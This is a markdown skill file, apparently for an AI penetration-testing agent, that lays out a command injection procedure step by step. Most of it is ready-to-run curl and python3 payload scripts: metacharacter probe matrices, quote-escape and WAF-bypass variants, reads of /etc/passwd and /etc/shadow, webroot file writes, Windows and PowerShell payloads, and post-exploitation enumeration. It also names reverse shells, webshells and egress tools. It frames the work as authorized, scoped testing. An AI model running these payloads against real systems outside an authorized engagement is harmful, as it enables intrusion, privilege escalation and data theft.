---
name: command-injection
aliases: ["command-injection"]
category: vulnerabilities
description: Executable OS command injection procedure - classify the shell and quote context, probe metacharacters and wrapper delegations with exact curl and python3 blocks, bypass space, keyword and slash filters, confirm in band, and hand a silent sink to blind-evidence-and-exfil and blind-oracle-harness.
depends_on: []
---

# Command Injection

OS command injection turns user input into shell commands. The class is distinct from code-level
RCE: the sink is a shell, so the grammar is the shell's, the discovery is a parser question, and the
oracle is often not the response body. This skill owns discovery, context classification, payload
families, filter and WAF bypass, wrapper and delegation escapes, and in-band confirmation. It stops
at the point where the response carries nothing: the blind proof protocol is owned by
`blind-evidence-and-exfil`, and observable selection and extraction loops are owned by
`blind-oracle-harness`.

## Core principle: the two parsers

Every command injection happens where a string becomes a command:

```text
user input -> [application string handling] -> command string -> [shell parsing] -> execution
```

Your input passes through two parsers. The application may encode, trim, lowercase, validate or
quote it; the shell then splits, expands, substitutes and executes it. Bypassing one still leaves
the other, and bypassing both is execution. Every test below asks which of the two layers rejected
the input, because the fix and the payload both depend on the answer.

## Mechanism: the assumption that breaks

| Mechanism | The assumption that breaks | What you can see | First move |
|---|---|---|---|
| Direct interpolation | "this field is a string, not a command" | A diagnostic or export feature that takes a hostname, path or filter | Send `; id` and read the response or the error |
| Argument injection | "the command reads this as a value" | The app passes input as an argument to a fixed tool (`ping`, `tar`, `ffmpeg`) | Send a flag or a second argument where one value is expected |
| Wrapper delegation | "the wrapper validates its arguments" | `docker exec`, `ssh`, `kubectl exec`, `sudo`, `git` invoked by the server | Put the payload where the wrapper's command string begins |
| Filename and path | "a filename is data" | Backup, import, log rotation, archive or conversion features | Put a separator and a command in the filename |
| Quote context | "the quotes around the value are a boundary" | The same payload breaks, or errors differently, inside a quoted context | Close the quote, inject, reopen it |
| Validator side effect | "a rejected request did not execute" | A validation error for every input, including the exploit | Treat the rejection as a success signal and prove execution another way |
| Mail and header flags | "a mail header is text" | Contact forms and SMTP configuration that call sendmail | Inject flags or a second recipient through the header |
| Document conversion | "a converted document cannot execute" | PDF/image/office conversion, thumbnail and preview pipelines | Reach the converter's file or URL handling |
| Newline through a protocol | "the protocol value is one line" | CGI-style inputs, header values, batch and shell wrappers | Encode `%0a` or `%0d%0a` and watch for a second command |
| Device and network CLI | "the appliance's CLI is not a shell" | Network gear, printers, SNMP tools, diagnostics pages | Test the CLI's own separators and command chaining |
| Second-order storage | "the value was safe when stored" | A job, report or cron picks the stored value up later | Inject in the first request, trigger the second |
| CI interpolation | "event data is data" | Workflow files interpolating titles, branches or issue bodies | This is `supply-chain` and `cicd-security` territory; the shell grammar here still applies |

## Ownership and boundary

| Question | Owner |
|---|---|
| Shell grammar, context classification, discovery, filter bypass, wrapper escapes | this skill |
| The proof protocol for a sink with no output: baseline and differential timing, negative controls, conditional probes, callback token mechanics, data carriage, the blind evidence bar | `blind-evidence-and-exfil` |
| Which observable leaks, calibration, extraction loops, per-bit cost, stopping rules | `blind-oracle-harness` |
| CLI argument grammar where no shell is involved | `argument-injection` |
| Code-level sinks: eval, deserialization, template engines, expression languages | `rce`, `ssti` |
| Untrusted event data interpolated into CI scripts | `supply-chain`, `cicd-security` |
| The same injection behind a CSV injection, spreadsheet or file-format parser | the format's own class skill |

The boundary in practice:

- Response carries output, timing, error text or a state change: this skill owns the whole test.
- Response is constant for every payload: classify the context (Test 0), send one delay or callback
  probe, then hand off. Load `blind-evidence-and-exfil` for the proof protocol and
  `blind-oracle-harness` when the answer must be decoded bit by bit. This skill does not restate
  their callback format, chunking or extraction loops.
- No shell is involved and the target passes a value to a CLI flag: `argument-injection` owns that
  grammar. The overlap is the case where the app builds a shell string around a CLI, which is Test 4
  here.

## Discovery signals

| Signal | Where to find it | Why it is vulnerable |
|---|---|---|
| Network diagnostic tools (ping, traceroute, nslookup, dig, whois) | Admin panels, diagnostics pages, ISP portals | A user-supplied host or IP reaches a shell directly |
| File conversion endpoints | Export, PDF generation, image processing | The server shells out to ImageMagick, LibreOffice, Ghostscript, wkhtmltopdf |
| Backup and restore | Admin panels, database management | Filenames and database names reach tar, pg_dump, mysqldump |
| Health check endpoints | `/ping`, `/health`, `/status`, `/diag` | A hostname input reaches ping or traceroute |
| Email sending with user-controlled headers | Contact forms, SMTP configuration | sendmail flags are injectable through headers |
| SSL certificate generation | CSR submission, certificate management | openssl command-line argument injection |
| DNS zone management | DNS hosting panels | nsupdate and zone compilation take attacker values |
| Build and CI webhooks | `/hooks/build`, `/api/pipeline` | Branch names and commit messages reach a shell |
| Git operations | Repository management UIs | The clone URL and log arguments flow to git |
| Video and audio transcoding | Media processing pipelines | The media parser and ffmpeg argument injection |
| Log analysis and search | Log viewers, SIEM dashboards | grep, awk and sed run with user-supplied patterns |
| Import and export | Data migration tools | Filename metacharacters in shell pipelines |
| Printer and device management | Printer configuration | SNMP and vendor CLI wrappers |
| System monitoring and SNMP | Network management systems | OID and community strings reach device CLIs |

## Attack surface

### Direct command injection

The input is interpolated into a shell string:

```python
# vulnerable
os.system(f"ping {user_input}")
subprocess.call(f"nslookup {user_input}", shell=True)
```

### Argument injection

The input becomes an argument, not the command name. `shell=False` does not save you when the
command itself interprets its arguments as behaviour:

```python
# vulnerable in a different way: user controls args, not the command
subprocess.call(["ping", "-c", "4", user_input])

# user_input = "--help" or a value that the tool turns into a file read or a hook
# the shell never parsed a separator; the tool did the work
```

### Wrapper and delegation injection

The server executes a wrapper whose argument grammar has its own meaning:

```text
docker exec {container} {command}
ssh {host} {command}
kubectl exec {pod} -- {command}
sudo {command}
git {subcommand}
```

### Filename and path injection

The input lands in a file operation command:

```python
os.system(f"tar -czf {user_filename}.tar.gz {directory}")
# user_filename = "backup; id #" -> tar -czf backup; id #.tar.gz directory
```

## Shell metacharacter reference

### Unix (sh, bash, zsh, dash)

| Character | Function | Blind-friendly | Works in |
|---|---|---|---|
| `;` | Command separator | No | All shells |
| `&` | Background, then continue | No | All shells |
| `&&` | AND (runs if the previous succeeds) | No | All shells |
| `\|\|` | OR (runs if the previous fails) | No | All shells |
| `\|` | Pipe output to the next command | Yes | All shells |
| Backtick | Command substitution | Yes | sh, bash, zsh |
| `$()` | Command substitution | Yes | bash, zsh, dash |
| Newline | Command separator in some contexts | Yes | All shells |
| `%0a` | URL-encoded newline | Yes | CGI and HTTP-to-shell pipelines |
| `%0d%0a` | CRLF separator | Yes | HTTP-to-shell pipelines |

### Windows cmd.exe

| Character | Function |
|---|---|
| `&` | Command separator |
| `&&` | AND |
| `\|\|` | OR |
| `\|` | Pipe |
| `%0a` | Newline in batch files |
| `%0d%0a` | CRLF in batch and HTTP pipelines |

### Windows PowerShell

| Character | Function |
|---|---|
| `;` | Command separator |
| `\|` | Pipe |
| `$(...)` | Subexpression |
| Backtick | Escape character (not backslash) |
| `%0a` | Newline |

## Test 0: Context classification

Before payloads, classify the sink. The classification decides the escape, the oracle and the
handoff, and it is cheap to do from one benign request and one probe.

```bash
# in-image: curl, python3, jq
# platform: chain-building(vulnclass="command-injection") for the chain skeleton and proof bar
# platform: program_intel(action="scope", platform="<platform>", handle="<handle>") for scope and rules
BASE=https://app.example
WORK=/tmp/cmdi; mkdir -p "$WORK"; cd "$WORK" || exit 1
printf 'base=%s\nwork=%s\n' "$BASE" "$WORK"
```

```bash
# fingerprint from a benign request and from a deliberately invalid one
curl -s -D "$WORK/benign.headers" "$BASE/diag?host=127.0.0.1" -o "$WORK/benign.body" -w 'benign %{http_code} %{size_download}\n'
curl -s -D "$WORK/bad.headers" "$BASE/diag?host=not-a-host!!!!" -o "$WORK/bad.body" -w 'bad    %{http_code} %{size_download}\n'
grep -iE '^(server|x-powered-by|via|x-aspnet|x-runtime|x-php|x-backend)' "$WORK/benign.headers"
python3 - "$WORK" <<'PY'
import os, sys
work = sys.argv[1]
for name in ("benign", "bad"):
    body = open(os.path.join(work, name + ".body"), "rb").read()
    print(name, len(body), body[:160].decode("utf-8", "replace").replace("\n", " "))
PY
```

Classification checklist, answered before the first payload:

- [ ] Operating system: Linux, Windows or a BSD/appliance (from headers, error text, response style)
- [ ] Shell: sh, bash, zsh, cmd.exe, PowerShell, a vendor CLI or an interpreter wrapper
- [ ] Quote context: none, single quoted, double quoted, JSON string, XML text, URL parameter
- [ ] Expected input shape: IP, hostname, filename, path, filter, URL, enum value
- [ ] Output visibility: in band, error only, blind (constant response) or asynchronous
- [ ] Privilege: the service account is visible from the in-band probe if output exists

The platform records the request even when the response is boring, so capture before probing:

```text
# platform: traffic_search(host="app.example", contains="diag", limit=10)
# platform: traffic_get(id="<row id>")   -> the raw request and response pair
# platform: insert_assets(assets=[{type: "endpoint", url: "https://app.example/diag", method: "GET"}])
# insert_assets auto-scopes the exact host it is given; never insert a host outside the task scope
```

## Test 1: Character probe matrix

One request per metacharacter, all other bytes identical. The response class (status, length, hash,
timing) tells you which characters survive the application layer and reach the shell.

```bash
# in-image: curl, python3; one line per probe
URL="$BASE/diag"
for p in ';' '&' '&&' '||' '|' '`' '$(' $'\n' '%0a' '%0d%0a' '$IFS'; do
  enc=$(python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1], safe=""))' "$p")
  printf '%-10s ' "$p"
  curl -s -o "$WORK/probe.out" -w '%{http_code} %{size_download} %{time_total}\n' \
    "$URL?host=127.0.0.1$enc"
done
```

The same matrix as a differential harness, so status, length, digest and latency are compared
against the untouched baseline instead of eyeballed:

```python
# python3 diff_probe.py BASE PARAM: save as diff_probe.py and run: python3 diff_probe.py https://app.example host
import hashlib, sys, time, urllib.error, urllib.parse, urllib.request

def call(url):
    t0 = time.monotonic()
    req = urllib.request.Request(url, headers={"User-Agent": "obsidra-probe/1.0"})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            body, code = r.read(), r.status
    except urllib.error.HTTPError as e:
        body, code = e.read(), e.code
    return code, len(body), hashlib.sha256(body).hexdigest()[:12], round(time.monotonic() - t0, 3)

def show(label, url):
    code, size, sha, secs = call(url)
    print(f"{label:14} {code:>4} {size:>8} {sha} {secs:>7}s")

base, param = sys.argv[1], sys.argv[2]
show("baseline", f"{base}?{param}=127.0.0.1")
for payload in ("127.0.0.1;id", "127.0.0.1&&id", "127.0.0.1|id", "127.0.0.1$(id)",
                "127.0.0.1`id`", "127.0.0.1%0aid", "127.0.0.1%0d%0aid", "127.0.0.1$IFS;id"):
    show(payload[:14], f"{base}?{param}={urllib.parse.quote(payload, safe='')}")
```

Reading the matrix:

| Observation | Reading | Next |
|---|---|---|
| `;id` and `|id` produce new output or a new error | The shell parsed the separator | Test 2, in-band confirmation |
| `;id` is stripped but a double-encoded variant passes | The application decodes once | Test 8, encoding chain |
| `$(id)` executes but `;` does not | The value is inside a quoted context | Test 7, quote escape |
| Every payload returns the same constant response | Blind or filtered | Test 11 after one delay probe |
| Quotes, backslashes and separators all error identically | A validator rejects the shape before the shell | Test 3, validator side effect |

## Test 2: In-band confirmation

When output returns, take the smallest commands that prove execution and identity, then stop
printing and start proving impact.

```bash
# in-image: curl; one command per probe, output filtered for the parts the report quotes
try_inband() {
  curl -s -G "$BASE/diag" --data-urlencode "host=127.0.0.1; $1" -o "$WORK/inband.out" \
    -w "cmd=[$1] code=%{http_code} size=%{size_download}\n"
  grep -aoE 'uid=[0-9]+\([a-z0-9_-]+\)|nt authority\\[a-z]+|Linux [^ ]+ [0-9.#-]+|Microsoft Windows [A-Za-z0-9 .]+' \
    "$WORK/inband.out" | head -3
}
try_inband 'id'
try_inband 'whoami'
try_inband 'hostname'
try_inband 'uname -a'
try_inband 'pwd; ls -la / | head -5'
```

Windows targets and cmd.exe contexts use the same shape with the platform's own commands:

```bash
# in-image: curl; cmd.exe separators are & && || and the command set is Windows-specific
curl -s -G "$BASE/diag" --data-urlencode 'host=127.0.0.1 & whoami' -o "$WORK/win.out" -w 'cmd %{http_code} %{size_download}\n'
grep -aoE 'nt authority\\[a-z]+|[A-Z]:\\[A-Za-z0-9_\\ .-]+' "$WORK/win.out" | head -3
curl -s -G "$BASE/diag" --data-urlencode 'host=127.0.0.1 & dir C:\' -o "$WORK/win2.out" -w 'dir %{http_code} %{size_download}\n'
head -c 300 "$WORK/win2.out"
```

```powershell
# PowerShell context: the separator is ; and the substitution syntax is $(...)
127.0.0.1; whoami
127.0.0.1; Get-Process | Select-Object -First 3
127.0.0.1; (Get-ChildItem C:\).Name
```

An in-band hit is proof of execution. It is not yet a finding: the finding needs the effect priced
(Chain to impact) and the request recorded (Test 2 capture block below).

```bash
# keep the exact pair for the report, and bind it later by id
curl -s -D "$WORK/hit.headers" -G "$BASE/diag" --data-urlencode 'host=127.0.0.1; id' -o "$WORK/hit.body"
head -1 "$WORK/hit.headers"; head -c 200 "$WORK/hit.body"
# platform: traffic_search(host="app.example", contains="host=127.0.0.1")
# platform: traffic_get(id="<hit row id>") and traffic_get(id="<baseline row id>")
```

## Test 3: Validator side effect and error-based oracles

A rejection is not a negative. Validation code must handle the value before it can judge it, and
that handling is where execution can happen. The strongest published shape of this: an endpoint
answered HTTP 400 with a fixed thirteen-byte body to both the benign request and the request that
executed a command as root, four minutes apart (given-003), and the rejected certificate in a TLS
path had already evaluated the command inside its CN (given-019, synack-056).

```bash
# in-image: curl, python3; same request shape, only the value changes
printf 'harmless\n' > /tmp/harmless.txt
curl -s -X POST "$BASE/legacy/upload" -F 'file=@/tmp/harmless.txt' -F 'application_userid=1' \
  -o "$WORK/v_benign.out" -D "$WORK/v_benign.hdr" -w 'benign %{http_code} %{size_download}\n'
curl -s -X POST "$BASE/legacy/upload" -F 'file=@/tmp/harmless.txt' -F 'application_userid="1; sleep 5"' \
  -o "$WORK/v_payload.out" -D "$WORK/v_payload.hdr" -w 'payload %{http_code} %{size_download} %{time_total}\n'
cmp -s "$WORK/v_benign.out" "$WORK/v_payload.out" && echo 'identical bodies: response is not the oracle'
```

Error-based discrimination is the cheap oracle when bodies differ:

```text
input 127.0.0.1      -> normal output, for example "PING 127.0.0.1: 56 data bytes"
input 127.0.0.1; id  -> output or an error containing uid=33(www-data)
input ' OR 1=1; id   -> a different error class than the baseline, or a filtered response
```

The error text also answers the filter question: the characters named in a parser error are often
the characters the application blocks. Record the pair of error classes; the difference between
them is the oracle, not the message content.

```bash
# in-image: python3; classify the two responses side by side
python3 - "$WORK/v_benign.out" "$WORK/v_payload.out" <<'PY'
import hashlib, sys
for path in sys.argv[1:]:
    body = open(path, "rb").read()
    print(path, len(body), hashlib.sha256(body).hexdigest()[:12], body[:120])
PY
```

## Test 4: Argument injection at the shell boundary

When the application builds a command string and appends a fixed tool with attacker arguments, the
separator is not the payload: the argument is. This is the overlap with `argument-injection`, kept
here because the value still reaches a shell string built by the application.

```bash
# in-image: curl; the value lands where the fixed tool reads it
# the request shape is the same; only the value changes
curl -s -G "$BASE/diag" --data-urlencode 'host=127.0.0.1 -o /tmp/x'  -o "$WORK/a1.out" -w 'flag      %{http_code} %{size_download}\n'
curl -s -G "$BASE/diag" --data-urlencode 'host=127.0.0.1 -c 1'      -o "$WORK/a2.out" -w 'arg-count %{http_code} %{size_download}\n'
curl -s -G "$BASE/diag" --data-urlencode 'host=127.0.0.1 && id'     -o "$WORK/a3.out" -w 'separator %{http_code} %{size_download}\n'
# same probe with the separator absent, to separate argument handling from shell handling
curl -s -G "$BASE/diag" --data-urlencode 'host=--version' -o "$WORK/a4.out" -w 'option    %{http_code} %{size_download}\n'
```

Tool-specific argument shapes worth one probe each when the fingerprinted command is known: `ping`
(`-c`, `-f`, `-p`), `nslookup`/`dig` (`@server`, filename options), `tar` (`--checkpoint-action`),
`git clone` (`--upload-pack`, `--config`), `openssl s_client`/`x509` (`-CAfile`, output flags),
`ffmpeg`/ImageMagick (output paths and delegates), `find` (`-exec`), `curl`/`wget` (`-o`, `-T`,
`--post-file`). The grammar of those flags is `argument-injection`'s subject; here the question is
whether the application's command string lets the value become one of them.

## Test 5: Wrapper and delegation escapes

The server is the caller of the wrapper, so the payload must survive the server and land where the
wrapper's command string starts. The request is the same as Test 1 with the payload table below.

| Wrapper | What the server runs | Payload shape | Note |
|---|---|---|---|
| docker exec | `docker exec {container} {command}` | `id; cat /etc/shadow` as the command argument | If the container name is user-controlled, a running container is required |
| ssh | `ssh {host} "{user_input}"` | `remote_command; local_command` | The second command runs remotely when ssh succeeds and locally when it fails |
| kubectl exec | `kubectl exec {pod} -- {command}` | Everything after `--` is the container command | No `--` means flags of kubectl parse your value |
| sudo | `sudo {user_input}` | A recognised command runs with sudo, a crafted string runs through the shell | Usually the fastest privilege jump when the service user has sudo rules |
| find -exec | `find /path -name "{user_input}" -exec ...` | `file; id #` | The find matches nothing for `file`, then `id` executes |
| git | `git {subcommand} {user_input}` | Options such as `--upload-pack` and `--config` | The hook runs on the server side |

```bash
# in-image: curl; the payload replaces the value in the request already captured for this feature
WRAP="host=127.0.0.1; id; cat /etc/passwd | head -3"   # ssh/sudo shape
curl -s -G "$BASE/admin/system/exec" --data-urlencode "target=$WRAP" \
  -o "$WORK/wrap.out" -D "$WORK/wrap.hdr" -w 'wrapper %{http_code} %{size_download}\n'
head -c 300 "$WORK/wrap.out"
# payload table above applies: docker exec -> command argument, kubectl -> after --, find -> name
```

Wrapper chains usually answer a different question than direct injection: they show which command
the server is allowed to run and with which ambient credentials, which is the escalation half of the
finding.

## Test 6: Filename and path injection

Backup, archive, conversion and import features feed user-controlled names into shell pipelines.
The filename is often sanitised for path traversal but not for shell separators.

```bash
# in-image: curl; multipart filename and a JSON filename field are the two common positions
printf 'backup payload test\n' > /tmp/benign.txt
curl -s -F 'file=@/tmp/benign.txt;filename="backup; id #.tar.gz"' \
  -F 'directory=/var/www' "$BASE/api/backup" -o "$WORK/fname.out" -w 'multipart %{http_code} %{size_download}\n'
curl -s -X POST "$BASE/api/exports" -H 'Content-Type: application/json' \
  -d '{"format":"csv","filename":"report; id #"}' -o "$WORK/fname2.out" -w 'json %{http_code} %{size_download}\n'
head -c 200 "$WORK/fname.out"; echo; head -c 200 "$WORK/fname2.out"
```

The same shape appears in log rotation, image thumbnailing, audio conversion, PDF generation and
import tools. One probe per feature that takes a name or a path, then stop: the separator class is
the same and the third feature rarely teaches anything new.

## Test 7: Quote context and escape

The payload that works depends on how the value is embedded. Test the four contexts explicitly:

```bash
# in-image: curl; quote-break payloads, one per context
CTX='127.0.0.1'
curl -s -G "$BASE/diag" --data-urlencode "host=$CTX'; id; '"  -o "$WORK/q1.out" -w "single-close %{http_code} %{size_download}\n"
curl -s -G "$BASE/diag" --data-urlencode "host=$CTX\"; id; \""  -o "$WORK/q2.out" -w "double-close %{http_code} %{size_download}\n"
curl -s -G "$BASE/diag" --data-urlencode "host=$CTX' \$(id) '" -o "$WORK/q3.out" -w "subst-single %{http_code} %{size_download}\n"
curl -s -G "$BASE/diag" --data-urlencode "host=$CTX\" \$(id) \"" -o "$WORK/q4.out" -w "subst-double %{http_code} %{size_download}\n"
curl -s -G "$BASE/diag" --data-urlencode "host=\`id\`"          -o "$WORK/q5.out" -w "backtick     %{http_code} %{size_download}\n"
```

Escapes by context:

```text
inside single quotes:  ' $(id) ' or '; id; ' or '`id`' where the shell still expands it
inside double quotes:  " $(id) " and " `id` " expand; "; id; " closes and reopens
inside JSON string:    \" then a shell separator; the JSON layer decodes before the shell sees it
inside XML text:       ]]> or entity-decoded content, then the separator
```

The response difference between `q1` and `q2` is itself diagnostic: the context that changes the
error class is the context the value sits in.

## Test 8: Filter and WAF bypass

Filters are per-character, per-token or per-shape. Work through the families in the order the
application's error messages suggest, and stop at the first family that executes.

### Space bypass

```bash
# in-image: curl; same logical payload, different space representation
for p in '127.0.0.1;cat${IFS}/etc/passwd' '127.0.0.1;{cat,/etc/passwd}' '127.0.0.1;cat</etc/passwd' \
         '127.0.0.1;cat<>/etc/passwd' '127.0.0.1;X=$'"'"'cat\x20/etc/passwd'"'"';$X' '127.0.0.1;cat$IFS$9/etc/passwd'; do
  curl -s -G "$BASE/diag" --data-urlencode "host=$p" -o "$WORK/sp.out" -w "%{http_code} %{size_download}  $p\n"
done
```

Family list: brace expansion `{cat,/etc/passwd}`, `$IFS`, `${IFS}`, input redirection `cat</etc/passwd`,
read-write redirection `cat<>/etc/passwd`, hex-encoded space `X=$'cat\x20/etc/passwd'` then `$X`, and
`$IFS$9` where `$9` is an empty positional argument.

### Command keyword bypass

```bash
# in-image: curl; cat spelled five other ways
for p in '127.0.0.1;/bin/c?t /etc/passwd' "127.0.0.1;c'a't /etc/passwd" '127.0.0.1;c\a\t /etc/passwd' \
         '127.0.0.1;$(echo cat) /etc/passwd' '127.0.0.1;`echo cat` /etc/passwd' \
         '127.0.0.1;/bin/c${invalid}a${invalid}t /etc/passwd'; do
  curl -s -G "$BASE/diag" --data-urlencode "host=$p" -o "$WORK/kw.out" -w "%{http_code} %{size_download}  $p\n"
done
```

Family list: wildcard `/bin/c?t`, quote insertion `c'a't`, backslash `c\a\t`, variable expansion
between characters `c${x}a${x}t`, command substitution `$(echo cat)` and backtick substitution.

### Slash bypass

```bash
# in-image: curl; build a slash from a variable when / is filtered
for p in '127.0.0.1;${HOME:0:1}bin${HOME:0:1}cat${HOME:0:1}etc${HOME:0:1}passwd' \
         '127.0.0.1;cat${PWD:0:1}etc${PWD:0:1}passwd' \
         '127.0.0.1;$(echo . | tr "!-/" "!-0" | cut -c5)bin$(echo . | tr "!-/" "!-0" | cut -c5)cat'; do
  curl -s -G "$BASE/diag" --data-urlencode "host=$p" -o "$WORK/sl.out" -w "%{http_code} %{size_download}  $p\n"
done
```

### Blacklisted character bypass

| Blocked | Bypass |
|---|---|
| `;` | `%0a` newline, `%0d%0a` CRLF, a literal newline |
| `&` | `%26` |
| `\|` | `%7c` |
| `$` | `%24` |
| Backtick | `$(...)` instead |
| `$()` | Backtick instead |
| All shell metacharacters | Try newline injection and context-breaking with encoding; if both fail the value may be validated, not filtered |

### Encoding chain bypass

Each layer between the client and the shell may decode once. Count the decodes by sending the same
payload at each nesting depth:

```bash
# in-image: curl; the layer count is the finding
for p in '%3Bid' '%253Bid' '%25253Bid' '%26%26id' '\nid' '\\nid'; do
  curl -s -G "$BASE/diag" --data-urlencode "host=127.0.0.1$p" -o "$WORK/enc.out" -w "%{http_code} %{size_download}  $p\n"
done
```

Order of work when a family is blocked: alternative metacharacters, then encoding (URL, Unicode,
double), then command obfuscation (wildcard, quote insertion, variable expansion), then context
escape. Re-test the winning shape on the next request to confirm determinism before writing it up.

```bash
# a deterministic bypass is a bypass; a one-off success is noise
for i in 1 2 3; do
  curl -s -G "$BASE/diag" --data-urlencode 'host=127.0.0.1;id' -o "$WORK/rep.$i" -w "run$i %{http_code} %{size_download}\n"
done
sha256sum "$WORK"/rep.* 2>/dev/null | awk '{print $1}' | sort -u | wc -l
```

## Test 9: Windows and PowerShell contexts

```bash
# in-image: curl; cmd.exe and PowerShell shapes through the same sink
curl -s -G "$BASE/diag" --data-urlencode 'host=127.0.0.1 & dir C:\'       -o "$WORK/win3.out" -w 'cmd-dir %{http_code} %{size_download}\n'
curl -s -G "$BASE/diag" --data-urlencode 'host=127.0.0.1 & whoami /priv'  -o "$WORK/win4.out" -w 'cmd-whoami %{http_code} %{size_download}\n'
curl -s -G "$BASE/diag" --data-urlencode 'host=127.0.0.1; Get-ChildItem C:\' -o "$WORK/ps1.out" -w 'ps-list %{http_code} %{size_download}\n'
head -c 300 "$WORK/win3.out"; echo; head -c 300 "$WORK/ps1.out"
```

Windows payload families: `&` and `&&` separators, `|` pipes, `%0a` in batch contexts, environment
expansion `%USERNAME%` and `%COMPUTERNAME%`, `cmd /c` nesting, and PowerShell `;`, `|`, `$(...)`
with the backtick as the escape character. The command set differs; the parser rules are the same.

## Test 10: Polyglot payloads

When the operating system is unknown, a polyglot payload that behaves on both families saves a
round trip:

```text
; ping -n 5 127.0.0.1 || ping -c 5 127.0.0.1
  Windows: ping -n 5 succeeds, || is not triggered
  Unix: ping -n fails as an unknown flag, || triggers ping -c 5

| dir C:\ || ls /
  Windows: dir succeeds, || is not triggered
  Unix: dir is not a command, || triggers ls
```

```bash
# in-image: curl; one request that classifies the family by which branch runs
curl -s -G "$BASE/diag" --data-urlencode 'host=127.0.0.1; ping -n 5 127.0.0.1 || ping -c 5 127.0.0.1' \
  -o "$WORK/poly.out" -w 'polyglot %{http_code} %{size_download} %{time_total}\n'
grep -aoE 'TTL=|ttl=|bytes from|Received = ' "$WORK/poly.out" | head -3
```

## Test 11: The silent sink

A constant response does not mean the input was not executed. Classify, send one probe that would
change only timing or reach a callback, and hand off the proof.

Delay primitives, by target family (the class-specific part):

| Target | Primitive | Note |
|---|---|---|
| Unix, sh family | `sleep 5` | Portable, obvious in wall time |
| Unix, limited PATH | `ping -c 5 127.0.0.1` | Works where sleep is absent, about four seconds |
| Windows cmd | `timeout 5` or `ping -n 5 127.0.0.1 >nul` | `timeout` needs a console on some builds |
| PowerShell | `Start-Sleep -Seconds 5` | Same idea with PowerShell syntax |
| Appliance or busybox | Backticks first | The published appliance case used backtick substitution |

```bash
# in-image: curl; one delay probe, then hand the protocol to the blind skill
probe_delay() { curl -s -o "$WORK/blind.out" -w "delay %{http_code} %{size_download} %{time_total}\n" -G "$BASE/diag" --data-urlencode "host=$1"; }
probe_delay '127.0.0.1; sleep 5'
probe_delay '127.0.0.1; sleep 10'
cmp -s "$WORK/blind.out" "$WORK/benign.body" && echo 'body unchanged: in-band channel closed'
```

The file creation oracle is the last in-image option: if the target writes to a web-readable path,
create a file and fetch it over HTTP. It only works when the webroot is readable and the write path
is known, and the published appliance template that used this shape could not confirm its own
target because the endpoint never served the file back, which is exactly the case the handoff below
covers.

```bash
# in-image: curl; write a marker into a web-readable path, then fetch it over HTTP
curl -s -G "$BASE/diag" --data-urlencode 'host=127.0.0.1; touch /var/www/html/obsidra-cmdi.txt' -o /dev/null
curl -s -o /dev/null -w 'webroot marker %{http_code}\n' "$BASE/obsidra-cmdi.txt"
# clean up the marker when the target allows it; a file you leave behind is a side effect
curl -s -G "$BASE/diag" --data-urlencode 'host=127.0.0.1; rm -f /var/www/html/obsidra-cmdi.txt' -o /dev/null
```

Channel choice when the response is silent: in-band output first, timing next (it exists on every
OS), a callback last (it needs egress). The outbound primitives are the target's own: `curl`, `wget`,
`nc` and `ping` on Unix, `certutil` and PowerShell `Invoke-WebRequest` on Windows. How to embed the
token, which channel to choose and how data is carried are `blind-evidence-and-exfil`'s sections,
not restated here.

Then the handoff, explicitly:

- For the proof protocol - baseline and differential timing with medians, negative controls, the
  conditional probe (the published example was `uname | grep Linux && sleep 5`, given-008), the
  callback channel, and the evidence bar a blind finding must meet - load `blind-evidence-and-exfil`.
  That skill owns token embedding, channel selection, polling and data carriage; this skill does not
  restate them.
- For observable inventory, calibration and extraction loops when a value must be decoded a bit at
  a time, load `blind-oracle-harness`.
- Mint the callback with the platform, not a third-party domain:
  `oob_create(purpose="blind command injection in <feature>", ttl_minutes=60)`, read `configured`
  first, embed `url` or `<token>.<host_hint>` in the payload, then confirm with
  `oob_hits(token="<token>", after_id=0, wait_seconds=60)`. A callback recorded against this task is
  the only callback that can stand behind the finding.

## Test 12: Escalation path

Once execution is confirmed, the escalation is bounded by the account and the environment. Do the
minimum that prices the impact, in this order:

```bash
# enumerate: identity, kernel, privilege, network position, container boundary
enumerate() { curl -s -G "$BASE/diag" --data-urlencode "host=127.0.0.1; $1" -o "$WORK/enum.out"; head -c 300 "$WORK/enum.out"; echo; }
enumerate 'id; uname -a'
enumerate 'ps aux | head -10'
enumerate 'ip a 2>/dev/null || ifconfig'
enumerate 'env | cut -d= -f1 | sort | head -30'
enumerate 'cat /etc/passwd | head -5'
enumerate 'ls -la /var/run/docker.sock 2>/dev/null'
```

The full escalation vocabulary is enumerate, persistence (a reverse shell or a webshell write),
lateral movement (internal scanning and credential harvesting), then staged data extraction. The
first three are destructive by nature, so demonstration stops at the capability unless the program
explicitly allows otherwise.

Then, only as far as the program allows and the evidence needs:

1. Credential surface: read configuration files and environment names, not secret values. Name the
   key, not the value, in the report.
2. Persistence and pivoting are destructive and usually out of scope. Demonstrate the capability
   once (a file write in a writable directory you created, a socket to a host you are allowed to
   reach) and stop; do not install a backdoor on a production host.
3. Data access: read the minimum that proves the class - one config line, one user row - and record
   the count, not the contents.
4. If the container exposes a socket or a mounted credential path, that is a separate finding class:
   note it and hand it to `container-breakout-escape` or `cloud-credential-path`.

```bash
# confirm the effect with a second request, not by trusting the first response
curl -s -G "$BASE/diag" --data-urlencode 'host=127.0.0.1; touch /tmp/obsidra-cmdi-probe' -o /dev/null
curl -s -G "$BASE/diag" --data-urlencode 'host=127.0.0.1; ls -la /tmp/obsidra-cmdi-probe' -o "$WORK/effect.out" -w 'effect %{http_code} %{size_download}\n'
head -c 200 "$WORK/effect.out"
```

## Decision tree

1. Does the feature take a value that could reach a shell (host, path, filename, filter, header)?
   - No: move on. The discovery signals table is the checklist for the surface, not for the
     parameter.
   - Yes: classify context (Test 0) and capture the pair.
2. Does the response change for any metacharacter (Test 1)?
   - Yes: the application does not neutralise the character. Go to step 3.
   - No, constant response: the sink may be blind or the validator may reject shapes. Send one
     delay probe (Test 11), then `blind-evidence-and-exfil` for the protocol.
   - No, every shape errors identically: the validator rejects before the shell. Try the
     validator-side-effect question (Test 3) and the encoding chain (Test 8) before concluding.
3. Is the injected value inside quotes (Test 7)?
   - Yes: quote-break payloads first; a separator alone will be swallowed.
   - No: continue.
4. Does the application build a command string around a fixed tool (Test 4)?
   - Yes: argument shapes may execute without any separator. Try flags, output paths and option
     prefixes before separators.
   - No: continue with separators.
5. Which filter fired? Work the families in Test 8 in the order the error suggests: space, keyword,
   slash, blacklist, encoding, context. A deterministic repeat is required before calling it a
   bypass.
6. Is a wrapper between the server and the command (Test 5)?
